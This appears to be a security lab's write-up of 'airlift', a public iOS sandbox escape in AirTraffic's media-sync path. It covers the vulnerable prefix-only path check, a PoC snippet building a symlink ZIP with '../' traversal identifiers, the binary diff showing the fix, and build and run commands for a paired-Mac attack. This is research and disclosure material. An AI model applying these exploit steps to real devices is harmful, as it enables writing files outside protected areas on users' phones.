<!--
[INPUT]: the vendored 0xjohnnydev/airlift repo (commit e318739, 2026-10-18),
         its README, its cleanroom PoC (poc.py, host.m), the two AirTraffic
         framework binaries extracted from the on-disk dyld shared caches for
         24A446 (27.0.1) and 24B156 (27.2.1), and the a446->b156 AirTraffic
         diff markdown.
[OUTPUT]: what airlift is, its single-bug mechanism, an on-disk string+import
          match of the vulnerable sink against our target builds (24A446
          vulnerable, 24B156 fixed), its disjointness from every escape the
          lab already holds, and the build/run status.
[POS]: per-lead write-up for the sandbox-escape lane. It does NOT touch the
       kernel-R/W primitive verdict in ../BUG_INVENTORY_2026-11-27.md.
-->

# airlift — AirTraffic media-sync sandbox escape

**Verdict: LIVE on the target (iPhone 16e / `iPhone17,5` / iOS 27.0.1 /
`24A446`); public n-day; NEW to this lab.** The vulnerable sink is present on
`24A446` and is rewritten (resolve-then-contain) in `24B156` (27.2.1). No CVE,
no advisory entry — a silent fix.

- Upstream: `github.com/0xjohnnydev/airlift`, MIT (c) 2026 Johnny Franks
- Vendored rev: `e318739ca8b35b7eab6b2adc05e0131b1aa83449` (2026-10-18)
- PoC entry points: `cleanroom/poc.py` (driver) + `cleanroom/host.m` (Mac host)
- Author's framing: *"An AirTraffic sandbox escape for iOS 27.0"*, and
  explicitly *"it does not mean kernel access or control of the whole phone."*

Evidence classes: **[O]** observed on disk for the named build; **[I]** inferred;
**[U]** unverified (needs the device on USB). This receipt is **static** until
the run section; the on-device invitation is marked [U].

---

## 1. Why this is the "don't reinvent the wheel" answer

The lab already holds the app-side container escapes and must not re-report
them. Airlift is disjoint on **all three** axes — sink, trigger, escalation:

| Lab escape | Sink (vulnerable code) | Trigger | Escalation |
|---|---|---|---|
| CM-FD `CVE-2026-112706` | `mediaplaybackd` / CoreMedia bytestream XPC | app `fdleak` XPC | cross-container READ |
| WQ-C7 = `worse_query` / Erosion (row 17) | MCM `containermanagerd` class-7 part-domain | `<group>/Library/Caches` symlink | app-group sandbox token for any path |
| WQ-C13 = `bad_query` | MCM `containermanagerd` class-13 part-domain | `..×(n)` part-domain string | container path traversal |
| hotd0g | `siriactionsd` VoiceShortcuts + `PhotosFileProvider` | forged `fp:` item / bookmark | read/write `mobile` roots |
| **airlift (THIS)** | **AirTraffic / `ATAirlock` `-[ATAirlock processCompletedAsset:]`** | **Mac-side AFC + Books media sync of a ZIP with a symlink** | **write/read one file outside the Media area** |

Airlift shares **no** code, service, or primitive with any row above. It is a
**service sandbox escape** (a media-sync daemon crossing its own file boundary),
not an app-container escape — see §4 for the threat-model note.

---

## 2. The bug (one bug, no chain)

`ATAirlock` is the component of the device-side `AirTraffic` framework that
stages a synced media asset under `/var/mobile/Media/Airlock/` and then moves
it to its final destination. On `24A446` the move is guarded by a **string
prefix check only**:

```objc
// -[ATAirlock processCompletedAsset:]  — 24A446 (4026.110.1)
// Books "Persistent ID" reaches asset.identifier with no path validation:
NSString *source =
    [@"/var/mobile/Media/Airlock/Book"
        stringByAppendingPathComponent:asset.identifier];   // unchecked, keeps '..'

// FileComplete.AssetPath controls asset.path:
NSString *destination =
    [[@"/var/mobile/Media/"
        stringByAppendingPathComponent:asset.path]
        stringByStandardizingPath];

// This checks the path STRING, not where a symlink resolves:
if (![destination hasPrefix:@"/var/mobile/Media/"]) {          // <-- the only guard
    os_log("Cannot move asset outside of AFC root: %@", destination);
    return;
}
[fileManager moveItemAtPath:source toPath:destination error:&error];  // follows links
```

The prefix test runs on the **unresolved string**. A symlink that survives ZIP
extraction defeats it: the string still starts with `/var/mobile/Media/`, but
`moveItemAtPath:` resolves the link, so the write lands outside Media. Two moves
chain it — the first relocates the symlink below Media, the second uses it as
part of the destination and writes the payload outside. The PoC builds exactly
this archive:

```python
# cleanroom/poc.py
archive.writestr(entry("a/b/c/jump", stat.S_IFLNK | 0o777), b"../../../var/tmp")
archive.writestr(entry("payload",  stat.S_IFREG | 0o600), canary)
identifiers = [
    f"../../{source}/a/b/c/jump",     # the link
    f"../../{source}/payload",        # the canary
    posixpath.relpath(f"/var/tmp/{leaf}", AIRLOCK),   # where the move should land
]
```

The canary is written to `/var/tmp`, read back over AFC, and byte-compared
(`exactBytesRecovered`). Nothing is left behind; unrelated Books content is
preserved.

**[O] The fix is a resolve-then-contain rewrite**, landing in `24B156`:

| Signal | `24A446` (4026.110.1) | `24B156` (4026.200.21) |
|---|---|---|
| `"Cannot move asset outside of AFC root"` | present | **gone** |
| `"…beneath AFC root"` (move / mkdir / fail) | absent | **present ×3** |
| `"Could not open AFC root %@: %{errno}d"` | absent | **present** |
| `_open` / `_mkdirat` / `_unlinkat` / `_renameatx_np` imports | **absent** | **present** |
| `"Airlock destination directory not present, creating %@"` | present | gone |
| `"File already exists at %@, removing"` | present | gone |
| `-[ATAirlock processCompletedAsset:]` size | 1788 B | 2164 B |

The new imports are precisely the fd-relative primitive set (`openat`-style):
`24B156` opens the AFC root once, then performs `mkdirat` / `renameatx_np` /
`unlinkat` **relative to that fd**, so a symlink cannot walk the destination out
of the root. That is the airlift fix and it is absent from `24A446`.

### [O] Binary identities (extracted from the local shared caches)

| Build | extract | sha256 | UUID | source version |
|---|---|---|---|---|
| `24A446` | `.analysis/airtraffic/24A446/AirTraffic` | `8048de90b47ce9ddaa1b6e3a9a5dbffefa95bd5574a1badad28446e7ea95b76c` | `3A4190FB-834F-3B52-B424-83C6BFAA78D5` | `4026.110.1` |
| `24B156` | `.analysis/airtraffic/24B156/AirTraffic` | `decc339bf85e86327599a7eb0dfe2198cf375d69652fc1b47128f23cfb0a1d96` | `E0D28D42-9E2D-30F5-B647-C03A8D83881C` | `4026.200.21` |

Reproduce:
```
ipsw dyld extract .analysis/glyph_24A446/24A446__iPhone14,6/dyld_shared_cache_arm64e \
    /System/Library/PrivateFrameworks/AirTraffic.framework/AirTraffic -o .analysis/airtraffic/24A446 --objc
ipsw dyld extract .analysis/glyph_24B156/24B156__iPhone14,6/dyld_shared_cache_arm64e \
    /System/Library/PrivateFrameworks/AirTraffic.framework/AirTraffic -o .analysis/airtraffic/24B156 --objc
nm -u .analysis/airtraffic/{24A446,24B156}/AirTraffic | grep -E '_renameatx_np|_mkdirat|_unlinkat'
strings -a .analysis/airtraffic/24A446/AirTraffic | grep 'Cannot move asset outside of AFC root'
```

---

## 3. Liveness

Build order: `… < 24A446 (27.0.1) < 24B119 (27.2) < 24B156 (27.2.1)`.
The sink is unpatched on `24A446` and patched on `24B156` ⇒ **live on the
target**. Consistent with the upstream note ("iOS 27.0 RC `24A435`"), widened
by one point release.

The stock PoC hard-gates on `ProductVersion == "27.0" && BuildVersion ==
"24A437"`. That gate is a target restriction, not a technical constraint. The
fork widens it in **one named block** (`[AIRLIFT-CONFIG]` in `host.m`), adding
`27.0.1` / `24A446`; all build-specific assumptions live in that block.

---

## 4. Threat model (honest scope)

Airlift is driven **from a paired Mac** over USB (`com.apple.afc` +
`AirTrafficHost` media sync). It is **not** reachable from an app-side mach
service, so it is not a `SPBYHelper` (`svclookup`) candidate: it needs a host
that can start an AFC session and a Books sync. Demonstrated capability:

- **write** a fresh file outside Media (PoC target `/var/tmp`; README lists
  `/var/mobile`, `…/Documents`, `…/Library`, `…/Library/Preferences`,
  `…/Library/Caches`, `…/Library/SpringBoard`, `…/Library/SMS`,
  `…/Library/Safari`, `…/Containers`, `…/Containers/Data/Application`,
  `…/Containers/Shared/AppGroup`, `/var/tmp`);
- **read** it back over AFC and byte-compare.

It is **not** kernel R/W and **not** whole-device control — the author says so,
and the standing verdict (`kread/kwrite = NONE`) is unchanged.

---

## 5. Build / run status

- **[O] Host built and signed** on this Mac:
  ```
  make -C results/airlift_24A446_2026-12-13/airlift/cleanroom
  # xcrun clang -fobjc-arc -O2 -Wall -Wextra -framework Foundation \
  #   .../MobileDevice .../AirTrafficHost host.m -o host
  # codesign --force --sign - host
  ```
  → `cleanroom/host`, Mach-O 64-bit arm64, sha256
  `89a68301ba556773c38e18ab0410bd38cc5ff8971950018e83c8e3e34668e037`.
  Patch vs upstream: `cleanroom/host.m` +21/−3 (the `[AIRLIFT-CONFIG]` block).
  `poc.py` sha256 `a26db073c5dcf49f746cf8488f40f9272f5632a057a012ec59be65cb58fc4602`
  (unmodified).
- **[U] On-device run — BLOCKED, device offline.** `idevice_id -l` empty;
  `devicectl` shows AiPhone `unavailable`; `iproxy 2224` still listening but no
  device behind it. The run command, ready for reconnect:
  ```
  ~/pwnenv/bin/python results/airlift_24A446_2026-12-13/airlift/cleanroom/poc.py \
      --device <DEVICE_UDID_16E>
  ```
  Success = `"ok": true`, `exactBytesRecovered: true`, `cleanupComplete: true`.
  **Do not treat the [O] static differential below as a runtime receipt.**

---

## 6. Reproduction / cleanup

- No device-side artifact is installed (the PoC is host-only). Nothing to
  uninstall. The PoC removes its own files and preserves unrelated Books data;
  it stops if a needed path already exists.
- The widened gate is one static block and one call site in `cleanroom/host.m`;
  revert with `git checkout cleanroom/host.m` in the vendored tree.

---

## 7. Disposition

| Field | Value |
|---|---|
| Class | service sandbox escape (AirTraffic `ATAirlock` file boundary) |
| Status | **`found` (live, target)**; on-device `[U]` pending reconnect |
| Sink | `AirTraffic` `-[ATAirlock processCompletedAsset:]` |
| Fix | `24B156` (27.2.1) resolve-then-contain (`_open`/`_mkdirat`/`_unlinkat`/`_renameatx_np` + "beneath AFC root") |
| Already found? | No — disjoint from CM-FD, WQ-C7, WQ-C13, hotd0g |
| Kernel R/W | No (unchanged: `NONE`) |
